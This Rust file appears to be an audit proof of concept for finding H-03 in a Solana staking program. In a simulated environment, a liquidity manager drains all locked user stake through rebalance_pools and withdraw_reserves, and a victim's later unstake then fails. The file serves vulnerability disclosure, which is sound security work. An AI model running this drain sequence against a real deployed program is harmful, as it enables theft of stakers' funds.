//! H-03: the liquidity manager drains all user principal with
//! `rebalance_pools(stake -> reserve)` + `withdraw_reserves`.
//!
//! The manager role is meant to work with reserves only. `rebalance_pools` moves
//! any amount out of `stake_vault` with no check against `total_staked + total_locked`,
//! and `withdraw_reserves` sends any amount of `reserve_vault` to the manager's own account.
//!
//! Only locked staking is used for the victims, so M-01 does not affect this PoC.
//! Run: `cargo run --bin manager_drain`

use poc::{
    custom_error, expect_ok, fetch_config, initialize_protocol_config, program_so_path, rebalance_pools,
    reserve_vault_pda, set_liquidity_manager, setup, stake_locked, stake_vault_pda, token_balance,
    unstake_locked, warp_seconds, withdraw_reserves, DEFAULT_LIQUID_RATE_BPS, DEFAULT_LOCKED_RATE_BPS, ONE_TOKEN,
};
use solana_sdk::signer::Signer;

const LOCKUP: i64 = 7 * 24 * 60 * 60;
/// StakeFlowError::InsufficientVaultBalance
const INSUFFICIENT_VAULT_BALANCE: u32 = 6015;

fn main() {
    let mut env = setup();
    println!("program: {}", program_so_path());
    expect_ok(
        initialize_protocol_config(&mut env, DEFAULT_LIQUID_RATE_BPS, DEFAULT_LOCKED_RATE_BPS),
        "initialize",
    );

    let stake = 1_000 * ONE_TOKEN;
    let (alice, _) = env.create_user(stake);
    let (bob, _) = env.create_user(stake);
    let (manager, manager_ata) = env.create_user(0);
    expect_ok(set_liquidity_manager(&mut env, &manager.pubkey()), "set_liquidity_manager");

    expect_ok(stake_locked(&mut env, &alice, stake), "alice stake_locked");
    expect_ok(stake_locked(&mut env, &bob, stake), "bob stake_locked");
    print_state(&env, &manager_ata, "alice and bob each stake_locked 1000");

    let vault = token_balance(&env.svm, &stake_vault_pda());
    expect_ok(rebalance_pools(&mut env, &manager, vault, true), "rebalance_pools stake -> reserve");
    print_state(&env, &manager_ata, "manager rebalance_pools(all of stake_vault, stake -> reserve)");

    expect_ok(withdraw_reserves(&mut env, &manager, vault), "withdraw_reserves");
    print_state(&env, &manager_ata, "manager withdraw_reserves(all)");
    assert_eq!(token_balance(&env.svm, &manager_ata), 2 * stake, "manager holds all user principal");

    warp_seconds(&mut env.svm, LOCKUP);
    let res = unstake_locked(&mut env, &alice);
    let code = custom_error(&res);
    println!("\nalice unstake_locked after lockup: {}", match &res {
        Ok(_) => "ok".to_string(),
        Err(_) => format!("FAILED, custom error {code:?} (InsufficientVaultBalance = {INSUFFICIENT_VAULT_BALANCE})"),
    });
    assert_eq!(code, Some(INSUFFICIENT_VAULT_BALANCE));
}

fn print_state(env: &poc::Env, manager_ata: &solana_sdk::pubkey::Pubkey, label: &str) {
    let cfg = fetch_config(&env.svm);
    println!("--- {label}");
    println!("stake_vault balance   : {}", fmt(token_balance(&env.svm, &stake_vault_pda())));
    println!("reserve_vault balance : {}", fmt(token_balance(&env.svm, &reserve_vault_pda())));
    println!("manager token X ATA   : {}", fmt(token_balance(&env.svm, manager_ata)));
    println!("config.total_locked   : {}", fmt(cfg.total_locked));
}

fn fmt(amount: u64) -> String {
    format!("{}.{:06} ({amount})", amount / ONE_TOKEN, amount % ONE_TOKEN)
}
